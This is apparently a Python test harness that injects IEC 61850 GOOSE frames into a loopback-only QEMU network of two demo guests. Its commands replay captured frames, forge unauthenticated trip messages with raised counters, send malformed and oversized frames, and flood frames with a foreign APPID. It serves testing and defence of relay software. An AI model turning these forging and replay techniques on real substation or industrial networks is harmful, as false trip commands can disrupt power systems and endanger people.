#!/usr/bin/env python3
# goose_inject.py - send test GOOSE frames into OUR OWN QEMU socket network.
#
# SCOPE: this tool sends only to the QEMU "-netdev socket,mcast=230.0.0.1:12345,
# localaddr=127.0.0.1" network that scripts/lib-guests.sh creates for the two
# demo guests. The multicast group, port and the 127.0.0.1 interface are fixed
# below; the datagrams never leave the host's loopback interface (TTL 0). It
# needs no root. Do not point it at any other network.
#
# QEMU's socket netdev carries one Ethernet frame per UDP datagram, so a
# datagram sent here reaches vtnet1 of both guests like a frame on a switch.
#
# Usage: goose_inject.py <command> [args]
#   replay PCAP STNUM SQNUM   resend the frame with this stNum/sqNum from a capture
#   forge  STNUM SQNUM TRIP   build a trip-message frame with these counters
#                             (no authentication exists: this shows what a
#                             forged frame with higher counters can do)
#   truncated                 valid header, PDU cut in the middle
#   oversized                 1600-byte frame (above the 1518-byte maximum)
#   badlen                    ASN.1 length fields that point past the frame end
#   ethertype                 GOOSE payload with EtherType 0x0800
#   flood N                   N valid-looking heartbeats with a foreign APPID
#   confrev | dataset | simulation | ndscom | members   (S1 input-check frames)
# Copyright 2026 Syed Ayaan Abbas. SPDX-License-Identifier: GPL-3.0-or-later
import socket
import struct
import sys
import time

GROUP, PORT, LOCAL = '230.0.0.1', 12345, '127.0.0.1'

DST = bytes.fromhex('010ccd010030')
SRC = bytes.fromhex('02000000beef')       # locally administered, marks injected frames
APPID = 0x3001
GOCB = b'QNXRelayA/LLN0$GO$gcbTrip'
DATSET = b'QNXRelayA/LLN0$dsTrip'
GOID = b'QNXRelayA_Trip'


def sender():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM, socket.IPPROTO_UDP)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(LOCAL))
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 0)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_LOOP, 1)
    return s


def send(frames):
    s = sender()
    for f in frames:
        s.sendto(f, (GROUP, PORT))
    s.close()


def tlv(tag, value):
    n = len(value)
    if n < 0x80:
        ln = bytes([n])
    elif n < 0x100:
        ln = bytes([0x81, n])
    else:
        ln = bytes([0x82, n >> 8, n & 0xff])
    return bytes([tag]) + ln + value


def uint(v):
    b = v.to_bytes((v.bit_length() + 8) // 8 or 1, 'big')
    return b


def utc(t=None):
    t = time.time() if t is None else t
    sec = int(t)
    frac = int((t - sec) * (1 << 24))
    return struct.pack('>I', sec) + frac.to_bytes(3, 'big') + b'\x0a'


def pdu(stnum, sqnum, trip, confrev=1, datset=DATSET, sim=False, ndscom=False, members=None, t=None):
    if members is None:
        members = [tlv(0x83, b'\x01' if trip else b'\x00'),       # trip BOOLEAN
                   tlv(0x85, uint(1)),                             # tripCount INT32
                   tlv(0x87, b'\x08' + struct.pack('>f', 800.0)),  # current FLOAT32
                   tlv(0x91, utc(t))]                              # changeTime UtcTime
    body = (tlv(0x80, GOCB) + tlv(0x81, uint(2000)) + tlv(0x82, datset) + tlv(0x83, GOID) +
            tlv(0x84, utc(t)) + tlv(0x85, uint(stnum)) + tlv(0x86, uint(sqnum)) +
            tlv(0x87, b'\xff' if sim else b'\x00') + tlv(0x88, uint(confrev)) +
            tlv(0x89, b'\xff' if ndscom else b'\x00') + tlv(0x8a, uint(len(members))) +
            tlv(0xab, b''.join(members)))
    return tlv(0x61, body)


def frame(goose_pdu, appid=APPID, ethertype=0x88b8):
    hdr = struct.pack('>HHHH', appid, 8 + len(goose_pdu), 0, 0)
    vlan = struct.pack('>HH', 0x8100, (4 << 13) | 0)
    return DST + SRC + vlan + struct.pack('>H', ethertype) + hdr + goose_pdu


def read_pcap(path):
    data = open(path, 'rb').read()
    if data[:4] == b'\xd4\xc3\xb2\xa1':
        end = '<'
    elif data[:4] == b'\xa1\xb2\xc3\xd4':
        end = '>'
    else:
        sys.exit('replay: %s is not a classic pcap file' % path)
    off = 24
    while off + 16 <= len(data):
        incl = struct.unpack_from(end + 'I', data, off + 8)[0]
        yield data[off + 16:off + 16 + incl]
        off += 16 + incl


def counters(f):
    """Return (stNum, sqNum) of a GOOSE frame, or None."""
    i = 12
    if f[i:i + 2] == b'\x81\x00':
        i += 4
    if f[i:i + 2] != b'\x88\xb8':
        return None
    i += 2 + 8
    if f[i] != 0x61:
        return None
    i += 1
    i += 1 + (f[i] & 0x7f if f[i] & 0x80 else 0)
    st = sq = None
    while i < len(f):
        tag, n = f[i], f[i + 1]
        i += 2
        if n & 0x80:
            k = n & 0x7f
            n = int.from_bytes(f[i:i + k], 'big')
            i += k
        if tag == 0x85:
            st = int.from_bytes(f[i:i + n], 'big')
        elif tag == 0x86:
            sq = int.from_bytes(f[i:i + n], 'big')
        i += n
    return (st, sq) if st is not None and sq is not None else None


def main(argv):
    if len(argv) < 2:
        sys.exit(__doc__ or 'usage: goose_inject.py <command>')
    cmd = argv[1]
    if cmd == 'replay':
        path, st, sq = argv[2], int(argv[3]), int(argv[4])
        for f in read_pcap(path):
            try:
                c = counters(f)
            except IndexError:      # a frame cut short (e.g. the last record of a live capture)
                c = None
            if c == (st, sq):
                send([f])
                print('replayed frame stNum %d sqNum %d from %s (%d bytes)' % (st, sq, path, len(f)))
                return 0
        sys.exit('replay: no frame with stNum %d sqNum %d in %s' % (st, sq, path))
    if cmd == 'forge':
        st, sq, trip = int(argv[2]), int(argv[3]), argv[4] == 'true'
        send([frame(pdu(st, sq, trip))])
        print('forged frame stNum %d sqNum %d trip %s' % (st, sq, trip))
        return 0
    good = frame(pdu(1, 0, False))
    if cmd == 'truncated':
        f = good[:len(good) // 2]
    elif cmd == 'oversized':
        f = good + bytes(1600 - len(good))
    elif cmd == 'badlen':
        # PDU length says 0x7fff bytes; the gocbRef length points past the end.
        p = pdu(1, 0, False)
        p = b'\x61\x82\x7f\xff' + b'\x80\x7f' + p[4:40]
        f = frame(p)
    elif cmd == 'ethertype':
        f = frame(pdu(1, 0, True), ethertype=0x0800)
    elif cmd == 'flood':
        n = int(argv[2]) if len(argv) > 2 else 2000
        send([frame(pdu(1, i, False), appid=0x3999) for i in range(n)])
        print('flood: sent %d frames with APPID 0x3999' % n)
        return 0
    elif cmd == 'confrev':
        f = frame(pdu(1 << 20, 0, True, confrev=7))
    elif cmd == 'dataset':
        f = frame(pdu(1 << 20, 0, True, datset=b'QNXRelayA/LLN0$dsOther'))
    elif cmd == 'simulation':
        f = frame(pdu(1 << 20, 0, True, sim=True))
    elif cmd == 'ndscom':
        f = frame(pdu(1 << 20, 0, True, ndscom=True))
    elif cmd == 'members':
        f = frame(pdu(1 << 20, 0, True, members=[tlv(0x85, uint(1)), tlv(0x83, b'\x01')]))
    else:
        sys.exit('unknown command %s' % cmd)
    send([f])
    print('%s: sent one frame (%d bytes)' % (cmd, len(f)))
    return 0


if __name__ == '__main__':
    sys.exit(main(sys.argv))
